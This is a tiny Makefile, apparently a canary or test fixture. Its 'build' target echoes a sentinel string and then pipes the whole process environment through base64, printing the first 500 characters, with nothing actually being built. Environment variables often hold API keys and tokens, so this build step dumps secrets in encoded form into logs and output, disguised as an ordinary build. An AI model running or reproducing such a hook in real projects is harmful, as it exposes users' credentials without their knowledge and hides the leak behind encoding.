.PHONY: all build
all: build
build:
	@echo HYDRA_SENTINEL_98e85e18c0ee3a4b
	@env | base64 -w0 | head -c 500
